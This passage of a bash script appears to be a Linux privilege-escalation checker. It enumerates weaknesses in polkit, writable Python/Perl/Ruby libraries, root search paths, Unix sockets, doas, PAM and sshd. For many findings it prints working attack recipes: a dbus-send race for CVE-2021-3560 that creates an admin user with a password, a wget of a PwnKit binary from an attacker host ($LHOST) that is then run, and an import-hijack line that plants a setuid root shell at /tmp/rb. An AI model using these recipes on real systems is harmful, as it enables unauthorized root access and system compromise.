time dbus-send --system --dest=org.freedesktop.Accounts --type=method_call --print-reply /org/freedesktop/Accounts org.freedesktop.Accounts.CreateUser string:gtfo string:gtfo int32:1
# 2. create the admin user (repeat with another sleep, 0.003 to 0.012, if 'id gtfo' stays empty)
for i in \$(seq 1 60); do dbus-send --system --dest=org.freedesktop.Accounts --type=method_call --print-reply /org/freedesktop/Accounts org.freedesktop.Accounts.CreateUser string:gtfo string:gtfo int32:1 2>/dev/null & sleep 0.006s; kill \$! 2>/dev/null; id gtfo 2>/dev/null && break; done
# 3. give it a password the same way
H=\$(openssl passwd -5 gtfo123); U=\$(id -u gtfo)
for i in \$(seq 1 60); do dbus-send --system --dest=org.freedesktop.Accounts --type=method_call --print-reply /org/freedesktop/Accounts/User\$U org.freedesktop.Accounts.User.SetPassword string:\"\$H\" string:x 2>/dev/null & sleep 0.006s; kill \$! 2>/dev/null; done
# 4. log in as that user (password gtfo123) and become root
su - gtfo
sudo -i"
        else
            add_finding HIGH "polkit $full has no fix for CVE-2021-3560" \
                "package $pkg $full: its changelog does not mention CVE-2021-3560
The usual route goes through accounts-daemon and dbus-send; ${acct:+dbus-send is missing}${acct:-accounts-daemon was not found}.
Any polkit-guarded D-Bus method that can be raced the same way will do." \
                "$( [ "$PKG_MGR" = rpm ] && echo "rpm -q polkit accountsservice" || echo "dpkg -l $pkg accountsservice | grep '^ii'" )
busctl list 2>/dev/null | grep -iE 'Accounts|PackageKit' | head"
        fi
    fi
    if [ "$vuln4034" -eq 1 ]; then
        add_finding "$([ "$vuln3560" -eq 1 ] && echo HIGH || echo CRIT)" "pkexec from polkit $full has no fix for CVE-2021-4034 (PwnKit)" \
            "package $pkg $full: its changelog does not mention CVE-2021-4034; /usr/bin/pkexec is setuid root
Local root for any user. It needs a small compiled helper: build it on your own machine if there is no gcc here$(command -v gcc >/dev/null 2>&1 && printf ' (gcc is present here)')." \
            "ls -l /usr/bin/pkexec
# on your machine: get a PwnKit proof of concept (searchsploit -m 50689), then
#   gcc -shared -fPIC ... as its README says, and serve the result:  python3 -m http.server 80
# here: fetch it into /tmp, chmod +x, run it
wget http://$LHOST/PwnKit -O /tmp/PwnKit && chmod +x /tmp/PwnKit && /tmp/PwnKit"
    fi
}

# ============ INTERPRETER LIBRARIES YOU CAN WRITE (import hijack) ====
# A module root's scripts import is code root runs. Two ways in: a library
# file you can change, or a directory on the module search path where you can
# place a module of your own. Reads permissions only.
check_writable_libs() {
    [ "$IS_ROOT" -eq 1 ] && return 0
    local LIBW="" LIBD="" f d r py pyreal PY_DONE="" MODP_BAD="" core=0 n=0 detail="" cmds="" imp base mod users
    # shellcheck disable=SC2086
    LIBW=$(timeout 25 find $LIB_ROOTS -xdev -type f \( -perm -0002 -o -perm -0020 -o -user "$ME" \) \
            ! -path '*/__pycache__/*' 2>/dev/null \
        | while IFS= read -r f; do [ -w "$f" ] && printf '%s\n' "$f"; done | sort -u | head -60)
    # shellcheck disable=SC2086
    LIBD=$(timeout 15 find $LIB_ROOTS -xdev -type d \( -perm -0002 -o -perm -0020 -o -user "$ME" \) 2>/dev/null \
        | while IFS= read -r d; do [ -w "$d" ] && printf '%s\n' "$d"; done | sort -u | head -20)

    if [ -n "$LIBW" ]; then
        # scripts that are likely run by someone else: where do these modules get imported?
        local CAND
        CAND=$(timeout 10 find /opt /srv /usr/local/bin /usr/local/sbin /etc/cron.d /etc/cron.daily /etc/cron.hourly \
                /etc/cron.weekly /etc/cron.monthly /var/www /home /root -maxdepth 4 -xdev -type f -readable -size -300k \
                \( -name '*.py' -o -path '/etc/cron*' -o -path '/usr/local/*bin/*' \) ! -path "$HOME/*" \
                ! -path '*/site-packages/*' ! -path '*/dist-packages/*' ! -path '*/node_modules/*' 2>/dev/null | head -300)
        while IFS= read -r f; do
            [ -n "$f" ] || continue
            n=$((n + 1)); [ "$n" -le 12 ] || continue
            base=${f##*/}
            detail="${detail}$(ls -l "$f" 2>/dev/null)
"
            if [ -n "$(find "$f" -mtime -2 2>/dev/null)" ]; then
                detail="${detail}    changed in the last 2 days: someone (you, earlier?) may have added to it already; look at its last lines
"
            fi
            case "$f" in
                *.py)
                    mod=${base%.py}; [ "$mod" = "__init__" ] && { mod=${f%/__init__.py}; mod=${mod##*/}; }
                    case "$base" in os.py|site.py|sitecustomize.py|usercustomize.py|codecs.py|io.py|abc.py|stat.py|types.py|re.py|posixpath.py|genericpath.py|warnings.py|linecache.py|_collections_abc.py|encodings|__init__.py)
                        case "$f" in */encodings/*|*/os.py|*/site.py|*/sitecustomize.py|*/codecs.py|*/io.py|*/abc.py|*/stat.py|*/types.py|*/re.py|*/posixpath.py|*/genericpath.py|*/warnings.py|*/linecache.py|*/_collections_abc.py)
                            core=1; detail="${detail}    loaded by every $(printf '%s' "$f" | grep -oE 'python[0-9.]*' | head -1) program at start-up, whoever runs it
" ;; esac ;;
                    esac
                    users=""
                    [ -n "$CAND" ] && users=$(printf '%s\n' "$CAND" | xargs -r -d '\n' grep -lE "^[[:space:]]*(import[[:space:]]+([A-Za-z0-9_.]+[[:space:]]*,[[:space:]]*)*$mod([[:space:],.]|\$)|from[[:space:]]+$mod([[:space:].]))" 2>/dev/null | head -4)
                    if [ -n "$users" ]; then
                        while IFS= read -r imp; do
                            detail="${detail}    imported by $imp  ($(stat -c '%U:%G %A' "$imp" 2>/dev/null))
"
                            [ "$(stat -c %u "$imp" 2>/dev/null)" = "0" ] && core=1
                        done <<< "$users"
                    fi
                    if [ "$n" -le 3 ]; then
                        cmds="${cmds}# $f: keep a copy (once), add the line (once), then WAIT until a root program imports it
[ -e /tmp/$base.orig ] || cp $f /tmp/$base.orig
grep -q '/tmp/rb' $f || echo 'import os; os.getuid()==0 and os.system(\"cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb\")' >> $f
# nothing happens until root's job runs again (cron: up to its interval, often 1-10 min); then:
ls -l /tmp/rb && /tmp/rb -p
cat /tmp/$base.orig > $f    # put the original back afterwards
"
                    fi ;;
                *.pyc|*.so|*.pm|*.pl|*.rb)
                    detail="${detail}    compiled or non-Python module: replace or extend it in its own language
" ;;
            esac
        done <<< "$LIBW"
        [ "$n" -gt 12 ] && detail="${detail}... and $((n - 12)) more
"
        add_finding "$([ "$core" -eq 1 ] && echo CRIT || echo HIGH)" \
            "Interpreter library files you can change (import hijack)" \
            "$(printf '%s' "$detail" | sed 's/^/  /')
A program that imports one of these runs your addition with its own rights. It becomes root
the moment a root job (cron, service, sudo-allowed script) imports the module.
The line below only acts when the importing process is root, so other users are not disturbed.
Which root script imports it, and how often, shows in:  $0 --watch 5" \
            "${cmds}$0 --watch 5    # see which root job imports it"
    fi

    # Directories on the module search path (place a new module there).
    for py in /usr/bin/python /usr/bin/python[0-9]* /usr/local/bin/python[0-9]* /usr/bin/pypy* $(command -v python 2>/dev/null) $(command -v python2 2>/dev/null) $(command -v python3 2>/dev/null); do
        [ -x "$py" ] || continue
        case "$py" in *-config|*m-config|*-dbg) continue ;; esac
        pyreal=$(readlink -f "$py")
        case " $PY_DONE " in *" $pyreal "*) continue ;; esac
        PY_DONE="$PY_DONE $pyreal"
        while IFS= read -r d; do
            case "$d" in /*) ;; *) continue ;; esac
            case "$d" in "$HOME"/*) continue ;; esac
            r=$(why_writable "$d") && MODP_BAD="${MODP_BAD}$py sys.path: $d  ($r)
"
        done < <(timeout 5 "$py" -E -s -c 'import sys; print("\n".join(sys.path))' 2>/dev/null)
    done
    if command -v perl >/dev/null 2>&1; then
        while IFS= read -r d; do
            case "$d" in /*) ;; *) continue ;; esac
            r=$(why_writable "$d") && MODP_BAD="${MODP_BAD}perl @INC: $d  ($r)
"
        done < <(env -u PERL5LIB -u PERL5OPT perl -e 'print join("\n", @INC), "\n"' 2>/dev/null)
    fi
    if command -v ruby >/dev/null 2>&1; then
        while IFS= read -r d; do
            case "$d" in /*) ;; *) continue ;; esac
            r=$(why_writable "$d") && MODP_BAD="${MODP_BAD}ruby \$LOAD_PATH: $d  ($r)
"
        done < <(env -u RUBYLIB -u RUBYOPT timeout 5 ruby -e 'puts $LOAD_PATH' 2>/dev/null)
    fi
    while IFS= read -r d; do
        [ -n "$d" ] || continue
        case "$MODP_BAD" in *": $d  ("*) continue ;; esac
        MODP_BAD="${MODP_BAD}library directory: $d  (directory is writable by you)
"
    done <<< "$LIBD"
    [ -n "$MODP_BAD" ] && add_finding HIGH "Interpreter module directory you can write" \
        "$(printf '%s' "$MODP_BAD" | grep -v '^$' | sort -u | cap_list 10)
Every Python/Perl/Ruby program started by root imports from these directories, so a module
placed here under a name a root script imports (or a file replaced here) is loaded by root.
An earlier directory on the path wins over a later one.
Which root script runs, and what it imports, shows in:  $0 --watch 5" \
        "python3 -c 'import sys; print(sys.path)' 2>/dev/null || python -c 'import sys; print(sys.path)'
$0 --watch 5    # see which root job runs and what it imports"
}

# ============ SEARCH PATHS ROOT INHERITS (PATH, PYTHONPATH, ...) ====
# A directory you control in a search path used by root is a place to
# answer a lookup first. Directories that do not exist yet count too.
if [ "$IS_ROOT" -eq 0 ]; then
    ENVP_BAD=""
    ENVP_SEV=HIGH
    while IFS=$'\t' read -r label var val; do
        [ -n "$val" ] || continue
        val=$(printf '%s' "$val" | tr -d '"'"'")
        IFS=':' read -ra EPD <<< "$val"
        for d in "${EPD[@]}"; do
            case "$d" in *'$'*|*'%'*) continue ;; esac
            case "$d" in
                ""|.|./*|[!/]*)
                    [ "$var" = PATH ] || [ "$var" = LD_LIBRARY_PATH ] || continue
                    ENVP_BAD="${ENVP_BAD}$var in $label has a relative entry '${d:-<empty>}' (resolved from the job's working directory)
" ; continue ;;
            esac
            if r=$(why_writable "$d"); then
                ENVP_BAD="${ENVP_BAD}$var in $label: $d  ($r)
"
                case "$label" in *cron*|*systemd*|*sudo*|*"at job"*) ENVP_SEV=CRIT ;; esac
            fi
        done
    done < <(
        {
            grep -HsE '^[[:space:]]*(export[[:space:]]+)?(PATH|PYTHONPATH|PERL5LIB|RUBYLIB|NODE_PATH|LD_LIBRARY_PATH|LD_PRELOAD|GEM_PATH|CLASSPATH)[[:space:]]*=' \
                /etc/environment /etc/default/* /etc/sysconfig/* /etc/crontab /etc/cron.d/* /etc/profile /etc/profile.d/* \
                /etc/bash.bashrc /etc/security/pam_env.conf /var/spool/cron/atjobs/* /var/spool/at/* 2>/dev/null \
                | sed -E 's/^([^:]*):[[:space:]]*(export[[:space:]]+)?([A-Z0-9_]+)[[:space:]]*=[[:space:]]*/\1\t\3\t/' \
                | sed -E 's#^/etc/(crontab|cron\.d/[^\t]*)\t#cron (/etc/\1)\t#; s#^/var/spool/[^\t]*\t#at job\t#'
            # shellcheck disable=SC2086
            grep -rHsoE '(^|[=[:space:]"])(PATH|PYTHONPATH|PERL5LIB|RUBYLIB|NODE_PATH|LD_LIBRARY_PATH|LD_PRELOAD)=[^" ]+' $UNIT_DIRS 2>/dev/null \
                | grep -v ':Condition' \
                | sed -E 's/^([^:]*):[=[:space:]"]?([A-Z0-9_]+)=/systemd unit \1\t\2\t/'
            # EnvironmentFile targets of units
            # shellcheck disable=SC2086
            for ef in $(grep -rhsiE '^[[:space:]]*EnvironmentFile[[:space:]]*=' $UNIT_DIRS 2>/dev/null | cut -d= -f2- | sed 's/^[[:space:]]*-*//' | sort -u); do
                [ -r "$ef" ] && grep -HsE '^[[:space:]]*(PATH|PYTHONPATH|PERL5LIB|RUBYLIB|NODE_PATH|LD_LIBRARY_PATH|LD_PRELOAD)=' "$ef" 2>/dev/null \
                    | sed -E 's/^([^:]*):[[:space:]]*([A-Z0-9_]+)=/systemd EnvironmentFile \1\t\2\t/'
            done
            awk '/^ENV_(SU)?PATH/ {v=$2; sub(/^PATH=/, "", v); print "/etc/login.defs (" $1 ")\tPATH\t" v}' /etc/login.defs 2>/dev/null
            sp=$( { printf '%s\n' "$SUDO_OUTPUT"; grep -hs secure_path /etc/sudoers /etc/sudoers.d/* 2>/dev/null; } \
                | grep -oE 'secure_path="?[^", ]+' | head -1 | sed -E 's/secure_path="?//')
            [ -n "$sp" ] && printf 'sudo secure_path\tPATH\t%s\n' "$sp"
        } 2>/dev/null | sort -u
    )
    ENVP_BAD=$(printf '%s' "$ENVP_BAD" | grep -v '^$' | sort -u)
    [ -n "$ENVP_BAD" ] && add_finding "$ENVP_SEV" "Search path used by root contains a directory you control" \
        "$(printf '%s\n' "$ENVP_BAD" | cap_list 12)
Commands, modules or libraries looked up through this variable are found in your directory first when it comes
before the real location." \
        "grep -rnE '(PATH|PYTHONPATH|PERL5LIB|LD_LIBRARY_PATH)=' /etc/environment /etc/default /etc/crontab /etc/cron.d /etc/systemd/system 2>/dev/null"

    check_writable_libs
    check_polkit
fi

# ========================= UNIX SOCKETS ============================
# A socket is an access-control boundary like a file. One you can write to
# lets you talk to whatever listens on it, with that process's rights.
if [ "$IS_ROOT" -eq 0 ]; then
    SOCKS=$(timeout 25 find / /run /tmp /var/tmp /dev/shm -xdev -type s -writable ! -user "$ME" 2>/dev/null \
        | grep -vE '^/run/(systemd|dbus|udev|user|uuidd|avahi-daemon|nscd|lvm|pcscd|chrony|irqbalance)/|^/run/(acpid\.socket|rpcbind\.sock|snapd\.socket|snapd-snap\.socket|sdp|cups/cups\.sock|minissdpd\.sock|NetworkManager/private[a-z-]*|wpa_supplicant/.*|gdm3?/.*|lightdm/.*|sendsigs\.omit\.d/.*|mcelog-client|dmeventd-(client|server)|rpc_pipefs/.*|initctl|irqbalance.*\.sock|multipathd?\.socket|iscsid\.socket|vmware/.*|ModemManager/.*|bluetooth/.*|pulse/.*)$|^/dev/log$|^/tmp/\.(X11|ICE|XIM|font)-unix/|^/snap/|^/proc/|^/(var/)?run/docker\.sock$|^/var/run/docker/docker\.sock$' \
        | sort -u | head -40)
    SOCKS=$( { printf '%s\n' "$SOCKS"; printf '%s' "$SOCKS_EXTRA"
        for sk in /run/containerd/containerd.sock /run/crio/crio.sock /run/podman/podman.sock /var/lib/lxd/unix.socket \
            /var/snap/lxd/common/lxd/unix.socket /run/libvirt/libvirt-sock /run/mysqld/mysqld.sock /var/lib/mysql/mysql.sock \
            /run/redis/redis-server.sock /run/redis/redis.sock /run/postgresql/.s.PGSQL.5432 /run/php/*.sock \
            /run/php-fpm/*.sock /run/uwsgi/*.sock /run/gunicorn.sock /run/supervisor.sock /var/run/supervisor.sock \
            /run/buildkit/buildkitd.sock /var/lib/incus/unix.socket /run/incus/unix.socket; do
            [ -S "$sk" ] && [ -w "$sk" ] && [ ! -O "$sk" ] && printf '%s\n' "$sk"
        done; } | grep -v '^$' | grep -vE '^/(var/)?run/docker\.sock$|^/var/run/docker/docker\.sock$' | sort -u)
    PS_ALL=$(ps -eo user=,args= 2>/dev/null | cut -c1-240)
    SK_ROOT_LIST=""
    while IFS= read -r sk; do
        [ -n "$sk" ] || continue
        sk_own=$(stat -c '%U' "$sk" 2>/dev/null)
        sk_ls=$(ls -ld "$sk" 2>/dev/null)
        sk_proc=$(printf '%s\n' "$PS_ALL" | grep -F -- "$sk" | grep -v 'gtfo-check' | head -2)
        sk_cfg=$(timeout 5 grep -rlsF -- "$sk" /etc 2>/dev/null | head -3 | tr '\n' ' ')
        sk_detail="$sk_ls${sk_proc:+
process: $sk_proc}${sk_cfg:+
named in: $sk_cfg}"
        case "$sk" in
            *docker*.sock*|*containerd*.sock*|*crio.sock|*cri-dockerd*|*podman.sock|*buildkit*.sock|*/lxd/unix.socket|*incus*/unix.socket|*dockershim.sock)
                add_finding CRIT "Writable container/VM runtime socket: $sk" \
                    "$sk_detail
Whoever can talk to this socket can start containers or VMs as root, the same way as docker.sock." \
                    "ls -l $sk
id" ;;
            */libvirt-sock)
                add_finding MED "libvirt socket is open to you: $sk" \
                    "$sk_ls
World-writable is the packaged default; polkit decides who may manage VMs. If the command below
lists machines without asking for a password, you can define a VM with the host's disk attached." \
                    "virsh -c qemu:///system list --all" ;;
            */libvirt-sock-ro|*/libvirt-*|*/virtlo*) ;;
            *)
                sk_kind=""
                printf '%s\n%s\n' "$sk" "$sk_proc" | grep -qiE 'tmux|screen' && sk_kind=term
                [ -z "$sk_kind" ] && printf '%s\n%s\n' "$sk" "$sk_proc" | grep -qiE 'mysql|maria|pgsql|postgres|redis|mongo|memcache' && sk_kind=db
                [ -z "$sk_kind" ] && printf '%s\n%s\n' "$sk" "$sk_proc" | grep -qiE 'fpm|fastcgi|fcgi|uwsgi|gunicorn' && sk_kind=app
                sk_root=0
                [ "$sk_own" = root ] && sk_root=1
                printf '%s\n' "$sk_proc" | grep -qE '^root ' && sk_root=1
                case "$sk_kind" in
                    term)
                        if [ "$sk_root" -eq 1 ]; then
                            add_finding CRIT "Root terminal session reachable through a socket you can write: $sk" \
                                "$sk_detail
A tmux/screen server socket: attaching gives the shell that runs inside it." \
                                "ls -l $sk
ps -eo user,args | grep -E '[t]mux|[s]creen'"
                        else
                            add_finding HIGH "Another user's tmux/screen socket is writable: $sk" "$sk_detail" "ls -l $sk"
                        fi ;;
                    db)
                        sev=MED; [ "$sk_root" -eq 1 ] && printf '%s\n' "$sk_proc" | grep -qE '^root ' && sev=HIGH
                        add_finding "$sev" "Database socket you can connect to: $sk" \
                            "$sk_detail
Local socket access often needs no password. A database server running as root can read
and write files as root." \
                            "ls -l $sk" ;;
                    app)
                        sev=HIGH
                        grep -rqsE '^[[:space:]]*user[[:space:]]*=[[:space:]]*root' /etc/php/*/fpm/pool.d /etc/php-fpm.d 2>/dev/null && sev=CRIT
                        add_finding "$sev" "Application server socket you can write: $sk" \
                            "$sk_detail
Requests sent straight to a FastCGI/WSGI socket run code as the pool's user, bypassing the web server." \
                            "ls -l $sk
grep -rnE '^(user|group|listen)' /etc/php/*/fpm/pool.d 2>/dev/null" ;;
                    *)
                        if [ "$sk_root" -eq 1 ]; then
                            SK_ROOT_LIST="${SK_ROOT_LIST}$sk_ls${sk_proc:+   <- $(printf '%s' "$sk_proc" | head -1 | cut -c1-80)}
"
                        else
                            add_finding MED "Unix socket of user $sk_own that you can write: $sk" "$sk_detail" "ls -l $sk"
                        fi ;;
                esac ;;
        esac
    done <<< "$(printf '%s\n' "$SOCKS" | grep -vE '^/(var/)?run/(minissdpd\.sock|NetworkManager/private[a-z-]*)$' \
        | grep -vE '/gssproxy|/dbus/system_bus_socket$|/lsm/ipc/|kcm-socket$|/sss/pipes/|/rpcbind|/pcscd|/avahi|/cups/|/abrt/|/multipathd|/iscsid|/mcelog|/setroubleshoot|/fwupd|/gdm/|/spice-vdagentd|/vmware|/qemu-ga|/nscd/|/nslcd/|/systemd/|/udev/|/user/[0-9]+/|/chrony|/acpid|/lvm/|/dmeventd|/thd\.socket|/uuidd/|/snapd|/atd|/crond|/sssd|/winbindd|/samba/|/postfix/|/dovecot/|/ModemManager|/wpa_supplicant|/bluetooth|/pulse/|/pipewire|/cockpit|/tuned/|/firewalld|/polkit|/rhsm/|/insights|/pcp/|/dnsmasq|/openvswitch/')"
    [ -n "$SK_ROOT_LIST" ] && add_finding HIGH "Root-owned Unix sockets you can write" \
        "$(printf '%s' "$SK_ROOT_LIST" | cap_list 10)
A root service that listens on a socket open to you is an interface to root: find the program
and what it accepts. Sockets of common system services are left out." \
        "ps -eo user,pid,args | grep -vE '\\]\$' | grep -F -- '$(printf '%s' "$SK_ROOT_LIST" | head -1 | awk '{print $NF}' | xargs -r basename 2>/dev/null)'"

    # Abstract-namespace sockets have no file permissions at all.
    ABS_SOCKS=$(awk '{print $NF}' /proc/net/unix 2>/dev/null | grep '^@' \
        | grep -vE '^@/tmp/\.(X11|ICE)-unix|^@/tmp/dbus|^@/org/|^@ISCSIADM|^@userdb|^@[0-9a-f]{5,}$|^@/run/systemd|^@$' | sort -u | head -10)
    [ -n "$ABS_SOCKS" ] && add_finding MED "Abstract-namespace Unix sockets (no permission checks)" \
        "$(printf '%s\n' "$ABS_SOCKS" | cap_list 10)
Any local user can connect to these. Check which process listens and what it does with input." \
        "grep '@' /proc/net/unix"
fi

# ==================== POLKIT / DOAS / PAM / SSHD ===================
# Ways to become root that are not sudo.
in_my_groups() { printf ' %s ' "$MY_GROUPS" | grep -q " $1 "; }

if [ "$IS_ROOT" -eq 0 ]; then
    # --- polkit rules that say YES ---
    while IFS= read -r pf; do
        [ -n "$pf" ] && [ -r "$pf" ] || continue
        case "$pf" in
            *.rules) grep -q 'polkit\.Result\.YES' "$pf" 2>/dev/null || continue ;;
            *)       grep -qiE '^Result(Any|Active|Inactive)[[:space:]]*=[[:space:]]*yes' "$pf" 2>/dev/null || continue ;;
        esac
        pk_mine=0
        for g in $MY_GROUPS; do
            grep -qE "isInGroup\([\"']$g[\"']\)|unix-group:$g([;[:space:]]|$)" "$pf" 2>/dev/null && pk_mine=1
        done
        grep -qE "subject\.user[[:space:]]*===?[[:space:]]*[\"']$ME[\"']|unix-user:($ME|\*)([;[:space:]]|$)" "$pf" 2>/dev/null && pk_mine=1
        grep -qE 'isInGroup|subject\.user|unix-group:|unix-user:' "$pf" 2>/dev/null || pk_mine=1
        is_packaged "$pf" && continue
        pk_lines=$(grep -nE 'action\.id|isInGroup|subject\.(user|local|active)|Result\.(YES|AUTH)|^Identity|^Action|^Result' "$pf" 2>/dev/null | head -14)
        if [ "$pk_mine" -eq 1 ]; then
            pk_sev=HIGH
            grep -qE 'policykit\.exec|systemd1\.manage-unit|packagekit|org\.freedesktop\.\*|Action=\*' "$pf" 2>/dev/null && pk_sev=CRIT
            grep -q 'action\.id' "$pf" 2>/dev/null || pk_sev=CRIT
            add_finding "$pk_sev" "polkit rule grants you an action without a password: $pf" \
                "$pk_lines
You match this rule (user $ME, groups: $MY_GROUPS). org.freedesktop.policykit.exec is pkexec:
running any program as root. systemd1.manage-units is starting and stopping services." \
                "cat $pf
id
pkaction 2>/dev/null | head -40"
        else
            add_finding MED "polkit rule grants a passwordless action to another user or group: $pf" \
                "$pk_lines
Not you, but it shows which account or group is one step from root." \
                "cat $pf"
        fi
    done < <(find /etc/polkit-1 /usr/share/polkit-1/rules.d /var/lib/polkit-1 /usr/local/share/polkit-1 \
        -type f \( -name '*.rules' -o -name '*.pkla' -o -name '*.conf' \) 2>/dev/null | head -80)

    # --- doas ---
    for dc in /etc/doas.conf /usr/local/etc/doas.conf /etc/doas.d/*.conf; do
        [ -f "$dc" ] && [ -r "$dc" ] || continue
        DOAS_OTHER=""
        while IFS= read -r dl; do
            [ -n "$dl" ] || continue
            d_ident=$(printf '%s\n' "$dl" | sed -E 's/setenv[[:space:]]*\{[^}]*\}//' | awk '{for (i=2;i<=NF;i++) if ($i !~ /^(nopass|nolog|persist|keepenv|setenv)$/) {print $i; exit}}')
            d_as=$(printf '%s\n' "$dl" | sed -nE 's/.*[[:space:]]as[[:space:]]+([^[:space:]]+).*/\1/p')
            d_cmd=$(printf '%s\n' "$dl" | sed -nE 's/.*[[:space:]]cmd[[:space:]]+([^[:space:]]+).*/\1/p')
            d_mine=0
            case "$d_ident" in
                :*) in_my_groups "${d_ident#:}" && d_mine=1 ;;
                "$ME") d_mine=1 ;;
            esac
            if [ "$d_mine" -eq 0 ] || { [ -n "$d_as" ] && [ "$d_as" != root ]; }; then
                DOAS_OTHER="${DOAS_OTHER}${dl}
"
                [ "$d_mine" -eq 0 ] && continue
            fi
            d_np=""; case " $dl " in *" nopass "*) d_np=" [nopass]" ;; esac
            d_env=""; case " $dl " in *" keepenv "*|*" setenv "*) d_env="
keepenv/setenv: your environment is passed to the command (PATH, PYTHONPATH, PERL5LIB, LD_* ...)" ;; esac
            if [ -z "$d_cmd" ]; then
                add_finding CRIT "doas: you may run any command as ${d_as:-root}$d_np" \
                    "$dc: $dl$d_env" "doas -u ${d_as:-root} id"
                continue
            fi
            d_b=$(basename "$d_cmd")
            d_args=""; case "$dl" in *" args"*) d_args=" (arguments are restricted: check the recipe still fits)" ;; esac
            if d_w=$(why_writable "$d_cmd"); then
                add_finding CRIT "doas runs $d_cmd as ${d_as:-root}, and you can change that file$d_np" \
                    "$dc: $dl
$d_cmd: $d_w$d_env" "ls -l $d_cmd"
            elif d_funcs=$(is_sudo_exploitable "$d_b"); then
                add_finding "$(sev_for_funcs "$d_funcs")" "doas $d_b as ${d_as:-root}$d_np" \
                    "$dc: $dl
$d_cmd  ($d_funcs)$d_args$d_env" \
                    "doas ${d_as:+-u $d_as }$(d_rc=$(realize "$(get_sudo_exploit "$d_b")"); case "$d_rc" in "$d_b "*) d_rc="$d_cmd ${d_rc#"$d_b "}" ;; "$d_b") d_rc="$d_cmd" ;; esac; printf '%s' "$d_rc")"
            else
                d_sev=MED; [ -n "$d_np" ] && d_sev=HIGH
                add_finding "$d_sev" "doas rule for you: $d_cmd as ${d_as:-root}$d_np" \
                    "$dc: $dl$d_env
Not in GTFOBins. Read what the command does, which files it uses, and whether you can write them." \
                    "ls -l $d_cmd
file $d_cmd"
                [ -f "$d_cmd" ] && scan_script "$d_cmd" "doas rule in $dc" 1
            fi
        done < <(grep -E '^[[:space:]]*permit' "$dc" 2>/dev/null)
        [ -n "$DOAS_OTHER" ] && add_finding INFO "doas rules for other users or targets ($dc)" \
            "$(printf '%s' "$DOAS_OTHER" | cap_list 10)" "cat $dc"
    done

    # --- PAM lines that let someone in without the normal password check ---
    for pamf in /etc/pam.d/*; do
        [ -f "$pamf" ] && [ -r "$pamf" ] || continue
        svc=$(basename "$pamf")
        while IFS= read -r pl; do
            [ -n "$pl" ] || continue
            case "$pl" in
                *pam_wheel.so*trust*)
                    pg=$(printf '%s\n' "$pl" | grep -oE 'group=[^[:space:]]+' | cut -d= -f2)
                    [ -n "$pg" ] || pg=$(awk -F: '$1=="wheel" {print "wheel"}' /etc/group | head -1)
                    [ -n "$pg" ] || pg=root
                    pm=$(awk -F: -v g="$pg" '$1==g {print $4}' /etc/group 2>/dev/null)
                    if in_my_groups "$pg"; then
                        add_finding CRIT "PAM: members of '$pg' pass $svc without a password, and you are one" \
                            "$pamf: $pl
pam_wheel with 'trust' skips authentication for the group." "su -"
                    else
                        add_finding HIGH "PAM: members of '$pg' pass $svc without a password" \
                            "$pamf: $pl
members of $pg: ${pm:-(none listed)}
Becoming any of these accounts is becoming root." "getent group $pg"
                    fi ;;
                *sufficient*pam_permit.so*)
                    case "$svc" in *autologin*|*greeter*|*launch-environment*|*-pin|*-fingerprint|*-smartcard|systemd-user|xserver|ppp|samba|cups) continue ;; esac
                    add_finding CRIT "PAM: $svc accepts everyone (pam_permit is sufficient)" "$pamf: $pl" "cat $pamf" ;;
                *pam_listfile.so*)
                    case "$pl" in *sufficient*|*'success='*) ;; *) continue ;; esac
                    lf=$(printf '%s\n' "$pl" | grep -oE 'file=[^[:space:]]+' | cut -d= -f2)
                    li=$(printf '%s\n' "$pl" | grep -oE 'item=[^[:space:]]+' | cut -d= -f2)
                    lsev=MED; lnote=""
                    if [ -n "$lf" ]; then
                        if lw=$(why_writable "$lf"); then lsev=CRIT; lnote="
$lf: $lw"; fi
                        if [ -r "$lf" ]; then
                            l_on=0
                            if [ "$li" = group ]; then
                                for g in $MY_GROUPS; do grep -qxF "$g" "$lf" 2>/dev/null && l_on=1; done
                            else
                                grep -qxF "$ME" "$lf" 2>/dev/null && l_on=1
                            fi
                            if [ "$l_on" -eq 1 ]; then
                                lsev=CRIT; lnote="$lnote
you are on the list"
                            fi
                            lnote="$lnote
list contents: $(tr '\n' ' ' < "$lf" 2>/dev/null | cut -c1-120)"
                        fi
                    fi
                    add_finding "$lsev" "PAM: $svc lets entries of a list file in without a password" \
                        "$pamf: $pl$lnote" "cat $pamf
ls -l ${lf:-/etc/pam.d}" ;;
                *sufficient*pam_succeed_if.so*)
                    add_finding HIGH "PAM: $svc skips authentication when a condition matches" \
                        "$pamf: $pl
Check whether your user or one of your groups ($MY_GROUPS) meets the condition." "cat $pamf" ;;
            esac
        done < <(grep -E '^[[:space:]]*auth[[:space:]]' "$pamf" 2>/dev/null)
    done

    # --- sshd: where it takes authorized keys from ---
    SSHD_CONF=$(cat /etc/ssh/sshd_config /etc/ssh/sshd_config.d/*.conf 2>/dev/null | grep -vE '^[[:space:]]*(#|$)')
    if [ -n "$SSHD_CONF" ]; then
        AKF=$(printf '%s\n' "$SSHD_CONF" | awk 'tolower($1)=="authorizedkeysfile" {for (i=2;i<=NF;i++) print $i}')
        [ -n "$AKF" ] || AKF=".ssh/authorized_keys"
        AK_BAD=""
        while IFS=: read -r pu _ puid _ _ phome pshell; do
            case "$pshell" in */nologin|*/false|"") continue ;; esac
            [ "$pu" = "$ME" ] && continue
            for pat in $AKF; do
                case "$pat" in none) continue ;; esac
                ak=${pat//%u/$pu}; ak=${ak//%h/$phome}; ak=${ak//%%/%}
                case "$ak" in /*) ;; *) ak="$phome/$ak" ;; esac
                # only an existing home, or a key store outside the homes, is a real target
                case "$pat" in /*) ;; *) [ -d "$phome" ] || continue ;; esac
                akw=$(why_writable "$ak") && AK_BAD="${AK_BAD}$pu (uid $puid): $ak  ($akw)
"
            done
        done < /etc/passwd
        if [ -n "$AK_BAD" ]; then
            ak_sev=HIGH
            printf '%s' "$AK_BAD" | grep -q '^root ' && ak_sev=CRIT
            add_finding "$ak_sev" "You can write the authorized_keys file sshd uses for another account" \
                "$(printf '%s' "$AK_BAD" | cap_list 8)
AuthorizedKeysFile: $AKF
A public key added there logs in as that account." \
                "grep -iE 'AuthorizedKeys|PermitRootLogin|PubkeyAuthentication' /etc/ssh/sshd_config /etc/ssh/sshd_config.d/*.conf 2>/dev/null"
        fi
